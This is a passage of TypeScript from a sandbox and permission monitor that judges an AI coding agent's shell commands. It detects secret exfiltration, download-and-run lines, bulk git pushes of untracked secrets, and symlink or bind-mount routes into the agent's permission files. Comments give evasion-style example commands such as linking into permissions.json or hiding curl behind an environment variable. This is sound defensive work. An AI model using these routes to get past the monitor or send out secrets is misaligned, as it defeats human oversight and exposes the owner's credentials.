    /** Where the shell was before its last move (`cd -`), and whether `here` holds only along an `&&` chain. */
    let previous: string | undefined;
    let chained = false;
    for (const [index, command] of commands.entries()) {
      // A move made sure only by an `&&` chain (`cd A && cd B && rm x`): past the chain (`;`, `||`, `&`), it may not have run.
      if (chained && index > 0 && commands[index - 1].joint !== "&&") {
        here = undefined;
        chained = false;
      }
      if (command.subshell !== group) {
        // Entering one from the line's shell, or leaving one (for the line, or the next subshell).
        if (group === undefined) outside = here;
        else here = outside;
        group = command.subshell;
      }
      if (command.loop && movesInLoop) here = undefined;
      const unwrapped = unwrap(command.words);
      const wrapped = unwrapped && unwrapped.wrappers.every((wrapper) => this.systemProgram(wrapper, here)) ? unwrapped : undefined;
      const words = wrapped?.words ?? command.words;
      out.push({
        ...command,
        words,
        // The wrappers' words are gone from the front: so are their hints and globs.
        ...(command.hints ? { hints: command.hints.slice(command.words.length - words.length) } : {}),
        ...(command.patterns ? { patterns: command.patterns.slice(command.words.length - words.length) } : {}),
        env: [...command.env, ...(wrapped?.env ?? [])],
        // The values in front of it and its wrappers' words: they can name the installed app too (`CYPHER_DATA_DIR=~/.cypher cmd`).
        carried: [...(command.envValues ?? []), ...(wrapped ? command.words.slice(0, command.words.length - words.length) : [])],
        wrappers: wrapped?.wrappers ?? [],
        // A feeder's argument file is what it reads its names from (`xargs -a FILE`: iteration 2), as `< FILE` would be.
        reads: [...command.reads, ...feederArgFiles(command.words)],
        cwd: here,
        // A system shell whose script the reader read (`bash -c '…'`, `bash <<'EOF'`) only runs the commands that follow it.
        inert: isInert(words) || this.harmlessFilter(words, here) || (command.script === true && (words[0] === "eval" || this.systemProgram(words[0], here))),
        // A shell or interpreter reading code from its input, when the reader couldn't read that code.
        ...(command.script !== true && readsCode(words) && (command.reads.length > 0 || command.inputUnknown === true || commands[index - 1]?.joint === "|") ? { stdinCode: true } : {}),
      });
      if (!moves(command)) continue;
      // Where it moves the shell (final pass, `DIRECTORY_MOVES`): `cd [-L|-P] DIR`, `pushd DIR` (onto a stack), `popd`
      // (back to what the stack holds). Anything else (`cd -`, `pushd +N`, `CDPATH`, a scoped one): unknown from here.
      // A move reached only after an `&&` (iteration 2): what follows it in the same chain runs only if it moved.
      // Only when the rest of the line is that chain: a later `;`, `||` or `&` runs whether or not it moved.
      const onChain = command.scoped && index > 0 && commands[index - 1].joint === "&&" && !command.loop && command.subshell === commands[index - 1].subshell && commands.slice(index, -1).every((later) => later.joint === "&&" || later.joint === "|");
      const move = (command.scoped && !onChain) || process.env.CDPATH ? undefined : command.words[0] === "cd" && command.words[1] === "-" && command.words.length === 2 ? (previous === undefined ? undefined : { to: previous }) : directoryMove(command.words);
      if (move?.push && here !== undefined) stack.push(here);
      const before = here;
      here = move === undefined || here === undefined ? undefined : move.pop ? stack.pop() : resolvePath(here, move.to!);
      if (here !== undefined) previous = before;
      if (onChain && here !== undefined) chained = true;
    }
    return out;
  }

  /**
   * Whether a command is a filter that needs no leave ([`filterInputs`]):
   * the system's program, not one in a place the agent can write, reading
   * only its input and files commands in the sandbox may read.
   */
  private harmlessFilter(words: readonly string[], cwd: string | undefined): boolean {
    const inputs = filterInputs(words);
    if (inputs === undefined) return false;
    if (!this.systemProgram(words[0], cwd)) return false;
    return inputs.every((path) => {
      if (cwd === undefined && !isAbsolute(path)) return false;
      return this.verdict("read", this.classify(path, cwd)).kind === "allow";
    });
  }

  // --- What this task made ---------------------------------------------------

  /** Whether a path may ever be recorded as made: not sensitive, protected, the permission system's, the installed app's, a home or root. */
  private recordablePath(path: string): boolean {
    if (path === "/" || path === this.home || dirname(path) === path) return false;
    const classification = this.paths.classify(path);
    if (classification.zone === "sensitive" || classification.guard !== undefined) return false;
    if (this.paths.isPermissionSystem(path) !== undefined) return false;
    return !this.installedApp(path);
  }

  /** What `creationsOf` needs: canonical paths, and what may never be recorded. */
  private creationFacts(): CreationFacts {
    return {
      home: this.home,
      canonical: (path, cwd) => {
        if (cwd === undefined && !isAbsolute(path) && !path.startsWith("~")) return undefined;
        return this.paths.canonical(path, cwd ?? this.cwd);
      },
      // Already there: naming it (`mkdir -p ~/Developer/other`) does not make
      // it this task's, and a command the sandbox refused made nothing at all.
      recordable: (path) => this.recordablePath(path) && !existsSync(path),
    };
  }

  /** Repositories (shared git directories) by directory, for the catalogue. */
  private readonly repositories: Map<string, string | undefined>;

  /** What the catalogue (catalogue.ts) and the lifecycle table (lifecycle.ts) need from this machine. */
  catalogueFacts(): CatalogueFacts & LifecycleFacts {
    const git = (args: string[]) => {
      const result = spawnSync("git", args, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
      return result.status === 0 ? result.stdout.trim() : undefined;
    };
    return {
      ...this.creationFacts(),
      // What is the chat's anyway (its workspace, scratch) needs no entry.
      recordable: (path) => this.recordablePath(path) && !this.paths.inWorkspace(path) && !this.paths.inScratch(path),
      exists: (path) => {
        try {
          lstatSync(path);
          return true;
        } catch {
          return false;
        }
      },
      repository: (dir) => {
        if (dir === undefined) return undefined;
        if (!this.repositories.has(dir)) {
          const common = git(["-C", dir, "rev-parse", "--path-format=absolute", "--git-common-dir"]);
          let canonical: string | undefined;
          try {
            canonical = common ? realpathSync.native(common) : undefined;
          } catch {
            canonical = undefined;
          }
          this.repositories.set(dir, canonical);
        }
        return this.repositories.get(dir);
      },
      refExists: (repo, ref) => git(["--git-dir", repo, "rev-parse", "-q", "--verify", ref]) !== undefined,
      trusted: (program, cwd) => this.systemProgram(program, cwd),
      prHead: (pr) => this.prHead(pr),
      worktreeBranch: (path) => git(["-C", path, "symbolic-ref", "--short", "-q", "HEAD"]),
    };
  }

  /** Pull requests' head branches, by `repo#number`, as gh last said. */
  private readonly prHeads = new Map<string, string | undefined>();

  /** A pull request's head branch: its entity's, else gh's (once per pull request). */
  private prHead(pr: LedgerEntity): string | undefined {
    if (pr.head) return pr.head;
    if (!/^\d+$/.test(pr.name)) return undefined;
    const key = `${pr.repo ?? ""}#${pr.name}`;
    if (!this.prHeads.has(key)) {
      const args = ["pr", "view", pr.name, "--json", "headRefName", "-q", ".headRefName", ...(pr.repo && pr.repo.includes("/") && !pr.repo.startsWith("/") ? ["-R", pr.repo] : [])];
      const result = spawnSync("gh", args, { cwd: this.cwd, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 8000 });
      this.prHeads.set(key, result.status === 0 && result.stdout.trim() ? result.stdout.trim() : undefined);
    }
    return this.prHeads.get(key);
  }

  /** The line's commands as the catalogue reads them; undefined when it can't be read. */
  private catalogueCommands(command: string, cwd: string): LineCommand[] | undefined {
    try {
      const parsed = this.parse(command, cwd);
      if (parsed.kind === "opaque") return undefined;
      return this.commandsOf(parsed.commands, cwd);
    } catch {
      return undefined;
    }
  }

  /**
   * Before a command this chat runs: what it may create, and what is there
   * already (catalogue.ts). Settle it after the run (`settleCreated`).
   * Undefined when nothing is enforced or the line can't be read.
   */
  planCreated(command: string, cwd: string): (CreationPlan & { taints?: LedgerEntity[] }) | undefined {
    if (!this.enforcing) return undefined;
    const commands = this.catalogueCommands(command, cwd);
    if (!commands) return undefined;
    const taints = this.taintsOf(commands);
    // What it writes by redirection or `tee` is this task's (round 5): code it runs later is read (`taskWrote`).
    for (const item of commands) {
      for (const path of [...item.writes, ...(item.words[0] === "tee" ? item.words.slice(1) : [])]) {
        if (path !== UNKNOWN && !path.startsWith("-") && (item.cwd !== undefined || isAbsolute(path))) this.noteWritten(this.classify(path, item.cwd).path);
      }
    }
    const plan = this.created.plan(command, commands, this.catalogueFacts());
    return plan.candidates.length || taints.length ? { ...plan, ...(taints.length ? { taints } : {}) } : undefined;
  }

  /** The chat's taint ledger (ledger.ts `taintFile`): what its commands wrote from a secret. */
  private readonly taint: Ledger;

  /** What a line writes from a secret (risk.ts `secretWrites`), as taint entries. */
  private taintsOf(commands: readonly LineCommand[]): LedgerEntity[] {
    try {
      const facts = this.riskFacts();
      const found = secretWrites(commands, facts);
      return [
        ...found.paths.map((item) => ({ kind: "path" as const, name: item.path, from: item.from })),
        ...found.repos.map((item) => ({ kind: "repo" as const, name: this.paths.canonical(item.dir, this.cwd), from: item.from })),
      ];
    } catch {
      return [];
    }
  }

  /** Record a line's taints once it ran (a failed line wrote nothing for sure, but may have: kept unless it surely failed). */
  private settleTaints(plan: { taints?: LedgerEntity[]; command: string } | undefined, exitCode: number | undefined): void {
    if (!plan?.taints?.length) return;
    if (exitCode !== undefined && exitCode !== 0 && plan.taints.every((entity) => !existsSync(entity.name))) return;
    this.taint.record(plan.taints, plan.command);
  }

  /** The secret a canonical path holds by the taint ledger (it, or a folder holding it, was written from one). */
  taintedPath(path: string): string | undefined {
    return this.taint.all().find((entry) => entry.kind === "path" && entryCovers(entry, { kind: "path", name: path }))?.from;
  }

  /** The secret a repository holds by the taint ledger: one staged where `dir` is, or above or below it. */
  taintedRepo(dir: string): string | undefined {
    const at = this.paths.canonical(dir, this.cwd);
    return this.taint.all().find((entry) => entry.kind === "repo" && (isUnder(at, entry.name) || isUnder(entry.name, at)))?.from;
  }

  /** The folders of the permission system's patterns that have no wildcard (`<agent>/permissions.json` → `<agent>`), canonical. */
  permissionPlaces(): string[] {
    const places = new Set<string>();
    for (const pattern of this.config.permissionSystem) {
      if (pattern.startsWith("!") || pattern.startsWith("**")) continue;
      const dir = pattern.replace(/\/\*\*$/, "").replace(/\/[^/]*$/, "");
      if (!dir || /[*?[{]/.test(dir)) continue;
      places.add(this.paths.canonical(dir, this.cwd));
    }
    return [...places];
  }

  /** The first sensitive file inside an existing folder, hidden ones too (as an archiver reads it): breadth first, bounded. */
  secretInside(dir: string): string | undefined {
    const queue: [string, number][] = [[dir, 0]];
    let visited = 0;
    while (queue.length) {
      const [at, depth] = queue.shift()!;
      let names: string[];
      try {
        if (!statSync(at).isDirectory()) return undefined;
        names = readdirSync(at);
      } catch {
        continue;
      }
      for (const name of names) {
        if (++visited > SECRET_SCAN_LIMIT) return undefined;
        const path = join(at, name);
        if (this.paths.classify(path).zone === "sensitive") return displayPath(path, this.home);
        if (name === ".git" || depth >= SECRET_SCAN_DEPTH) continue;
        try {
          if (lstatSync(path).isDirectory()) queue.push([path, depth + 1]);
        } catch {
          // Gone.
        }
      }
    }
    return undefined;
  }

  settleCreated(plan: (CreationPlan & { taints?: LedgerEntity[] }) | undefined, result: { exitCode?: number; output?: string }): void {
    if (!plan) return;
    this.settleTaints(plan, result.exitCode);
    try {
      const made = this.created.settle(plan, result, this.catalogueFacts());
      const legacy = made.filter((entry) => entry.action === undefined && (entry.kind === "path" || entry.kind === "worktree" || (entry.kind === "branch" && entry.remote === undefined)));
      // The session keeps its own record too, for a Runtime that reads only that.
      if (legacy.length) {
        this.appendEntry?.(CREATED_ENTRY, {
          ...(legacy.some((entry) => entry.kind === "path") ? { paths: legacy.filter((entry) => entry.kind === "path").map((entry) => entry.name) } : {}),
          ...(legacy.some((entry) => entry.kind === "worktree") ? { worktrees: legacy.filter((entry) => entry.kind === "worktree").map((entry) => entry.name) } : {}),
          ...(legacy.some((entry) => entry.kind === "branch") ? { branches: legacy.filter((entry) => entry.kind === "branch").map((entry) => entry.name) } : {}),
          ...(this.chatId ? { chatId: this.chatId } : {}),
          createdAt: new Date().toISOString(),
        });
      }
    } catch {
      // Recording is best effort: a command that ran stays run.
    }
  }

  /**
   * Record what a command creates without its result: the worktrees,
   * branches, directories, dev instances and scratch files it names that
   * are not there yet (created.ts `creationsOf`). For replays and tests;
   * a real run plans and settles around the command (`planCreated`,
   * `settleCreated`).
   */
  noteCreated(command: string, cwd: string): void {
    if (!this.enforcing) return;
    const commands = this.catalogueCommands(command, cwd);
    if (!commands) return;
    this.settleTaints({ taints: this.taintsOf(commands), command }, undefined);
    const record = this.created.note(creationsOf(commands, this.creationFacts()), command);
    if (record) this.appendEntry?.(CREATED_ENTRY, record);
  }

  /** `PATH=… cmd` with literal values: the program the assignments make it, when it is the system's. */
  private resolveWithPath(program: string, assignments: readonly { name: string; value: string | undefined }[]): string | undefined {
    if (program.includes("/")) return undefined;
    if (!assignments.every((item) => item.name === "PATH" && item.value !== undefined && item.value !== "")) return undefined;
    const path = assignments.at(-1)!.value!;
    for (const dir of path.split(":")) {
      if (!dir || !isAbsolute(dir)) return undefined;
      const candidate = join(dir, program);
      if (!existsSync(candidate)) continue;
      // Only a program in a place the agent can't write.
      return this.systemProgram(candidate, this.cwd) ? candidate : undefined;
    }
    return undefined;
  }

  /**
   * Why a command's redirections keep a rule from vouching for it: a file
   * that commands in the sandbox may not read or write without asking.
   */
  private redirectProblem(item: LineCommand): string | undefined {
    for (const [capability, paths] of [["read", item.reads], ["write", item.writes]] as const) {
      const verb = capability === "read" ? "reads" : "writes";
      for (const path of paths) {
        if (path === UNKNOWN) return `it ${verb} a file known only when it runs`;
        if (item.cwd === undefined && !isAbsolute(path)) return `it ${verb} ${path} in a directory known only when it runs`;
        const classification = this.classify(path, item.cwd);
        if (this.verdict(capability, classification).kind !== "allow") return `it ${verb} ${displayPath(classification.path, this.home)}, which commands in the sandbox can't`;
      }
    }
    return undefined;
  }

  /** A built-in or user inspection command (risk.ts R0) that may run outside: the system's program, and git only in a repository it can trust. */
  private inspection(item: LineCommand, assessment: Assessment): boolean {
    if (assessment.tier !== "inspect" || item.words.length === 0) return false;
    if (!this.systemProgram(item.words[0], item.cwd)) return false;
    if (basename(item.words[0]) === "git" && !this.gitRepositoryTrusted(item.words, item.cwd)) return false;
    return true;
  }

  /**
   * Whether a command writes a file nobody approved: a redirection (`>`, `>>`, `&>`) into anything
   * but a device, unless an explicit grant covers that file. An inspection only reads, so one that
   * writes is not one: it may not leave the sandbox on its own, escalated or not, however writable the
   * sandbox says the file is. Outside, it writes wherever the path leads with nobody asked (audit A1);
   * so it asks instead. The owner's approval of the whole line (requestEscalation) still runs it.
   */
  private writesFiles(item: LineCommand): boolean {
    return item.writes.some((path) => !this.writeExplicitlyAllowed(path, item.cwd));
  }

  /** A write an inspection may make outside: a device every command writes, or a file an explicit grant covers. */
  private writeExplicitlyAllowed(path: string, cwd: string | undefined): boolean {
    if (path === UNKNOWN) return false;
    if (cwd === undefined && !isAbsolute(path)) return false;
    const canonical = this.classify(path, cwd).path;
    if (DEVICES.includes(canonical) || DEVICES.some((device) => device === "/dev/fd" && canonical.startsWith("/dev/fd/"))) return true;
    return this.fileGrant("write", canonical) !== undefined;
  }

  /** An allow rule vouches for a command: it matches, applies here, may see its variables, and its program is the one approved. */
  private allowRule(rules: readonly (CommandRule & { dangers?: string[] })[], item: LineCommand, assessment: Assessment): CommandRule | undefined {
    return rules.find(
      (rule) =>
        rule.decision === "allow" &&
        matchesQuietly(rule.match, item.words) &&
        item.env.every((name) => rule.env?.includes(name)) &&
        (assessment.tier !== "danger" || rule.acknowledgeDanger === true || (assessment.key !== undefined && rule.dangers?.includes(assessment.key))) &&
        this.programTrusted(item.words[0], item.cwd, rule) &&
        (basename(item.words[0]) !== "git" || this.gitRepositoryTrusted(item.words, item.cwd)),
    );
  }

  /** The risk tier of a whole line: its most dangerous command (risk.ts). */
  assess(command: string, cwd: string, depth = 0): LineAssessment {
    return this.paths.withMatchCache(() => this.assessUncached(command, cwd, depth));
  }

  private assessUncached(command: string, cwd: string, depth = 0): LineAssessment {
    const parsed = this.parse(command, cwd);
    if (parsed.kind === "opaque") return { ...assessOpaque(command, this.riskFacts(), false, cwd), commands: [], parsed };
    const commands = this.commandsOf(parsed.commands, cwd);
    const facts = this.riskFacts();
    // Code an interpreter runs (code.ts): read like the line around it, before its commands are judged.
    const code = this.codeFindings(commands, depth);
    // An inert builtin or a filter needs no rule, but its redirections can still be dangerous (`echo x >> ~/.zshrc`).
    const assessments = commands.map((item): Assessment => {
      if (!item.inert) {
        const own = assessCommand(item, facts);
        const found = code.get(item);
        return found ? withCode(own, found) : own;
      }
      return redirectRisk(item, facts) ?? { tier: "inspect" };
    });
    let worst: Assessment = { tier: "inspect" };
    // A floor finding outranks a judged one of the same tier wherever it stands in the line (b7-076: `docker compose
    // down -v` before `rm -rf …/cypher-permissions` hid the permission-system line, in a line and in a project script).
    for (const assessment of assessments) if (TIER_RANK[assessment.tier] > TIER_RANK[worst.tier] || (TIER_RANK[assessment.tier] === TIER_RANK[worst.tier] && assessment.floor && !worst.floor)) worst = assessment;
    if (downloadsAndRuns(commands) && !worst.floor) worst = { tier: "danger", kind: "downloads code and runs it", key: "download-run" };
    // A secret leaving the machine: the always-ask floor, for the line as a whole — the code it runs included.
    const exfiltration = exfiltrates(commands, facts, parsed.expands, code);
    const nested = [...code.values()].find((found) => found.floor)?.floor;
    const staged = exfiltration ? undefined : (this.defaultSink(commands) ?? this.operandFloor(commands, depth) ?? this.movedIntoSystem(commands) ?? this.feederSends(commands) ?? this.globbedInputSent(commands) ?? this.bulkStagedSecret(commands) ?? this.publishedSecret(commands) ?? (depth < MAX_CODE_DEPTH ? this.urlCarriedSecret(command, cwd, depth) : undefined));
    if (exfiltration) worst = { tier: "danger", kind: exfiltration, key: "secret-off-machine", floor: true };
    else if (staged) worst = { tier: "danger", kind: staged, key: staged.startsWith("changes the permission system") ? "permission-system" : "secret-off-machine", floor: true };
    else if (nested) worst = { tier: "danger", kind: nested.kind, key: nested.key, floor: true };
    else {
      // A write whose target is known only by what a listing could print (round 6, W5, risk.ts `runtimeWriteSets`).
      const listed = runtimeWriteSets(commands, facts);
      if (listed.length) worst = { tier: "danger", kind: listed[0], key: "permission-system", floor: true };
    }
    // A program hidden by an assignment in front of it (`GIT_TRACE=1 curl …`, `KUBECONFIG=… kubectl delete …`; shell.ts
    // keeps its name as the word's hint) is still that program for the floor (iteration 2): the floor's readers (data
    // flow, the permission system, denials, other tasks' work) read the line with it shown. The tier and the judge's
    // reading stay the hidden program's (the variable may change how it runs: the judge's concern).
    const revealed = parsed.commands.some(hiddenBehindEnv) ? this.commandsOf(parsed.commands.map(revealProgram), cwd) : undefined;
    // A link the line makes and then writes or reads through (`ln -sfn AGENT /tmp/ag && echo > /tmp/ag/permissions.json`):
    // the floor's readers read the later paths as where the link leads (iteration 2; links that already exist resolve).
    const linked = this.throughLinks(revealed ?? commands);
    const shown = linked ?? revealed;
    if (shown && !worst.floor) {
      const shownCode = this.codeFindings(shown, depth);
      const shownExfil = exfiltrates(shown, facts, parsed.expands, shownCode);
      const shownNested = [...shownCode.values()].find((found) => found.floor)?.floor;
      const shownOwn = shown.map((item) => (item.inert ? redirectRisk(item, facts) : assessCommand(item, facts))).find((assessment) => assessment?.floor);
      const shownListed = runtimeWriteSets(shown, facts);
      if (shownExfil) worst = { tier: "danger", kind: shownExfil, key: "secret-off-machine", floor: true };
      else if (shownNested) worst = { tier: "danger", kind: shownNested.kind, key: shownNested.key, floor: true };
      else if (shownOwn) worst = { ...shownOwn, tier: "danger" };
      else if (shownListed.length) worst = { tier: "danger", kind: shownListed[0], key: "permission-system", floor: true };
    }
    const opaqueCode = [...code.values()].flatMap((found) => (found.opaque ? [`${found.origin} (${found.language}): ${found.opaque}`] : []));
    const unresolved = commands.flatMap((item) => unresolvedWrites(item, facts));
    const scripts = [...code.values()].flatMap((found) => found.scripts ?? []);
    // A sourced file's variables matter only where the line uses a word known only when it runs (`$TARGET`).
    const dependsOnRuntime = commands.some((item) => item.words.includes(UNKNOWN) || item.writes.includes(UNKNOWN) || item.reads.includes(UNKNOWN));
    const unread = unreadParts(command).filter((what) => dependsOnRuntime || !what.startsWith("the variables "));
    const category = categoryOf(worst.kind);
    return { ...worst, ...(category ? { category } : {}), commands, assessments, parsed, ...(shown ? { shown } : {}), ...(opaqueCode.length ? { opaqueCode } : {}), ...(unresolved.length ? { unresolved } : {}), ...(scripts.length ? { scripts } : {}), ...(unread.length ? { unread } : {}) };
  }

  /**
   * A secret sent by staging a folder in bulk (final pass): a line that stages by folder or by everything (`git add .`,
   * `-A`, `--all`, a folder operand, `git commit -a`) and then pushes stages every file git doesn't ignore. Such a line
   * sends a secret when the working tree holds one git would add: an untracked secret no ignore rule hides (`git
   * ls-files -o --exclude-standard`), or any secret inside it when the same line first changes the ignore rules
   * (`.gitignore`, `.git/info/exclude`, `core.excludesFile`).
   */
  private bulkStagedSecret(commands: readonly LineCommand[]): string | undefined {
    const gitSub = (item: LineCommand) => {
      const words = unwrapped(item.words);
      if (basename(words[0] ?? "") !== "git") return undefined;
      let i = 1;
      while (i < words.length && words[i].startsWith("-")) i += /^-(C|c)$/.test(words[i]) ? 2 : 1;
      return { sub: words[i], rest: words.slice(i + 1) };
    };
    const bulk = commands.findIndex((item) => {
      const git = gitSub(item);
      if (!git) return false;
      if (git.sub === "add") return git.rest.some((word) => word === "." || word === "-A" || word === "--all" || word === "*" || word === ":/" || (word !== UNKNOWN && !word.startsWith("-") && item.cwd !== undefined && (() => { try { return statSync(this.classify(word, item.cwd).path).isDirectory(); } catch { return false; } })()));
      return git.sub === "commit" && git.rest.some((word) => /^-[a-zA-Z]*a[a-zA-Z]*$/.test(word) || word === "--all");
    });
    if (bulk < 0) return undefined;
    if (!commands.slice(bulk + 1).some((item) => gitSub(item)?.sub === "push")) return undefined;
    const at = commands[bulk].cwd;
    if (at === undefined) return undefined;
    const top = this.gitRootsOf(this.paths.canonical(at, this.cwd)).top;
    if (!top) return undefined;
    const ignoreFile = (path: string) => /(^|\/)\.gitignore$|\/\.git\/info\/exclude$/.test(path);
    const editsIgnore = commands.slice(0, bulk).some((item) => {
      const view = item.words.filter((word) => word !== UNKNOWN);
      return item.writes.some((path) => ignoreFile(path)) || (/^(sed|gsed|perl|truncate|rm|mv|cp|tee)$/.test(basename(view[0] ?? "")) && view.slice(1).some((word) => ignoreFile(word))) || (gitSub(item)?.sub === "config" && view.some((word) => /core\.excludesFile/i.test(word)));
    });
    if (editsIgnore) {
      const inside = this.secretInside(top);
      if (inside) return `sends a secret off this machine (${displayPath(inside, this.home)}, which this line un-ignores, stages and pushes) through git push`;
      return undefined;
    }
    // What the bulk add stages: its pathspecs (`git add src`), else the whole tree (`-A`, `.` at the top, `commit -a`).
    const add = gitSub(commands[bulk]);
    const specs = add?.sub === "add" ? add.rest.filter((word) => word !== UNKNOWN && !word.startsWith("-")) : [];
    const listed = spawnSync("git", ["-C", this.paths.canonical(at, this.cwd), "ls-files", "-o", "--exclude-standard", "--full-name", "-z", "--", ...(specs.length ? specs : [":/"])], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
    if (listed.status !== 0) return undefined;
    for (const name of listed.stdout.split("\0").slice(0, 2000)) {
      if (!name) continue;
      const classification = this.classify(join(top, name), top);
      if (classification.zone === "sensitive") return `sends a secret off this machine (${displayPath(classification.path, this.home)}, untracked and not ignored, which this line stages and pushes) through git push`;
    }
    return undefined;
  }

  /** The line's commands with paths under a link an earlier command of it makes rewritten to its target; undefined: none. */
  private throughLinks(commands: readonly LineCommand[]): LineCommand[] | undefined {
    const links: { link: string; target: string }[] = [];
    let changed = false;
    const out = commands.map((item) => {
      const rewrite = (whole: string): string => {
        if (whole === UNKNOWN || !links.length) return whole;
        // A sender's upload forms (`@file`, `key=@file;type=…`, `key=<"file"`) name their files (risk.ts `uploadFiles`).
        const sent = uploadFiles(whole);
        if (sent?.length) {
          let out = whole;
          for (const file of sent) {
            const inner = rewrite(file);
            if (inner !== file) out = out.replace(file, inner);
          }
          return out;
        }
        const word = whole;
        const path = item.cwd === undefined && !isAbsolute(word) ? undefined : this.paths.canonical(word, item.cwd ?? this.cwd);
        for (const { link, target } of links) {
          if (path === link || (path && path.startsWith(`${link}/`))) {
            changed = true;
            return target + path.slice(link.length);
          }
        }
        return word;
      };
      const next = links.length ? { ...item, words: [item.words[0], ...item.words.slice(1).map(rewrite)], writes: item.writes.map(rewrite), reads: item.reads.map(rewrite) } : item;
      const words = unwrapped(item.words);
      // Links made otherwise (iteration 3): a bind mount (`bindfs SRC DST`, `mount --bind SRC DST`), and inline code's
      // symlink calls (`os.symlink`, `fs.symlinkSync`, `File.symlink`): the path its literals lead from home or `/`, to
      // the link it names.
      if (item.cwd !== undefined) {
        const program = basename(words[0] ?? "");
        const operands = words.slice(1).filter((word) => !word.startsWith("-"));
        if ((program === "bindfs" || (program === "mount" && words.some((word) => word === "--bind" || word === "--rbind" || /bind/.test(word)))) && operands.length >= 2 && !operands.includes(UNKNOWN)) {
          const [source, target] = operands.slice(-2);
          links.push({ link: this.paths.canonical(target, item.cwd), target: this.paths.canonical(source, item.cwd) });
        }
        const inline = codeOf(runWords(item.words), UNKNOWN, undefined);
        if (inline && inline.source.from === "inline" && /\b(?:symlink|symlinkSync|symlink_to|make_symlink|link)\s*\(/.test(inline.source.text)) {
          const scan = scanCode(inline.source.text, inline.interpreter.language as Parameters<typeof scanCode>[1], secretName);
          const literals = [...inline.source.text.matchAll(/['"]([^'"\s]+)['"]/g)].map((match) => match[1]);
          // A home path the code builds (not the home-relative reading of a bare literal), else an absolute literal.
          const target = scan.paths.find((path) => path.startsWith("~/") && !literals.includes(path.slice(2))) ?? scan.paths.find((path) => path.startsWith("/") && literals.includes(path) && path.split("/").length > 2);
          const link = [...literals].reverse().find((text) => !text.startsWith("~") && !text.startsWith("/") && /^[\w.@+-][\w./@+-]*$/.test(text) && !/^(os|fs|path|shutil|pathlib)$/.test(text));
          if (target && link) links.push({ link: this.paths.canonical(link, item.cwd), target: this.paths.canonical(resolveText(target, this.home), item.cwd) });
        }
      }
      if (basename(words[0] ?? "") === "ln" && words.some((word) => /^-[a-zA-Z]*s/.test(word) || word === "--symbolic") && item.cwd !== undefined) {
        const operands = words.slice(1).filter((word) => !word.startsWith("-"));
        if (operands.length === 2 && !operands.includes(UNKNOWN)) {
          const target = this.paths.canonical(operands[0], item.cwd);
          let link = this.paths.canonical(operands[1], item.cwd);
          try {
            if (statSync(link).isDirectory() && !words.some((word) => /^-[a-zA-Z]*[nT]/.test(word))) link = join(link, basename(target));
          } catch {}
          links.push({ link, target });
        }
      }
      return next;
    });
    return changed ? out : undefined;
  }

  /** A floor finding of a command line a command may run (`operandLines`), read as a line of its own. */
  private operandFloor(commands: readonly LineCommand[], depth: number): string | undefined {
    if (depth >= MAX_CODE_DEPTH) return undefined;
    for (const { item, text } of this.operandLines(commands)) {
      let inner: LineAssessment;
      try {
        inner = this.assess(text, item.cwd ?? this.cwd, depth + 1);
      } catch {
        continue;
      }
      const by = item.words[0] === UNKNOWN ? (item.hints?.[0] ?? "the line") : basename(unwrapped(item.words)[0] ?? "");
      if (inner.floor && inner.kind) return `${inner.kind} (in a command line \`${by}\` is given to run)`;
    }
    return undefined;
  }

  /**
   * The command lines a command may run that the shell reader didn't read as such (iteration 3, defaults.ts): any
   * program not known not to run its operands (`PLAIN_PROGRAMS`, the remote runners, the local consumers) that is given
   * words starting with a command (`stdbuf -oL curl …`, `flock L scp …`, `fd -x curl …`, `uv run python -c …`), or an
   * operand whose text is one (`rg --pre 'curl …'`, `npx -c '…'`, `tmux new-session '…'`), a `trap`'s text, an
   * assignment's value a program runs (`GIT_SSH_COMMAND`, `LESSOPEN`, `GIT_EDITOR`: any variable whose value is a
   * command line), and a line read into a variable that the line then runs (`read c <<< '…'; $c`). Message and
   * search options' values are text (`TEXT_OPTIONS`).
   */
  private operandLines(commands: readonly LineCommand[]): { item: LineCommand; text: string }[] {
    const out: { item: LineCommand; text: string }[] = [];
    const runsUnknown = commands.some((item) => item.words[0] === UNKNOWN && !item.env.length);
    for (const item of commands) {
      const words = unwrapped(item.words);
      const program = basename(words[0] ?? "");
      // An assignment's value that is a command line (in front of a command, or on its own; the program it hides too).
      for (const value of item.envValues ?? []) {
        const text = value === UNKNOWN ? undefined : commandText(value);
        if (text) out.push({ item, text });
      }
      if (!program || words[0] === UNKNOWN) continue;
      // Options that run their value, whatever the program (`rg --pre CMD`, `fd -x CMD`, `npx -c CMD`, `--exec`).
      for (let at = 1; at < words.length - 1; at++) {
        if (!RUN_OPTIONS.test(words[at]) || words[at + 1] === UNKNOWN) continue;
        const text = commandText(words[at + 1]) ?? (COMMAND_STARTS.has(basename(words[at + 1])) ? words.slice(at + 1).join(" ") : undefined);
        if (text) out.push({ item, text });
      }
      if (program === "trap") {
        const text = words.slice(1).find((word) => !word.startsWith("-") && word !== UNKNOWN);
        const line = text ? (commandText(text) ?? (/\s/.test(text) ? text : undefined)) : undefined;
        if (line) out.push({ item, text: line });
        continue;
      }
      if (program === "read" && typeof item.input === "string" && runsUnknown) {
        const line = commandText(item.input);
        if (line) out.push({ item, text: line });
        continue;
      }
      if (item.inert || item.script === true || PLAIN_PROGRAMS.has(program) || REMOTE_RUNNERS.has(program) || LOCAL_CONSUMERS.has(program) || codeOf(words, UNKNOWN, undefined)) continue;
      // A package runner runs the package it names with the words after it (`npx np`, `pnpm dlx X`, `bunx X`, `uvx X`,
      // `pipx run X`, `uv run X`): that package is a program, whatever its name.
      const runner = PACKAGE_RUNNERS.find((row) => row.program === program && row.sub.every((word, at) => words[at + 1] === word));
      if (runner) {
        const rest = words.slice(1 + runner.sub.length);
        let at = 0;
        while (at < rest.length && rest[at].startsWith("-")) at += /^(--with|-p|--package|--python|--from|--spec)$/.test(rest[at]) ? 2 : 1;
        if (rest[at] !== undefined && rest[at] !== UNKNOWN && !rest.slice(at).includes(UNKNOWN)) out.push({ item, text: rest.slice(at).map((part) => (/^[\w@%+=:,./{}-]+$/.test(part) ? part : `'${part.replaceAll("'", `'\\''`)}'`)).join(" ") });
      }
      for (let at = 1; at < words.length; at++) {
        const word = words[at];
        if (word === UNKNOWN) continue;
        if (TEXT_OPTIONS.test(words[at - 1] ?? "")) continue;
        const name = basename(word);
        if (COMMAND_STARTS.has(name) && !word.includes(" ")) {
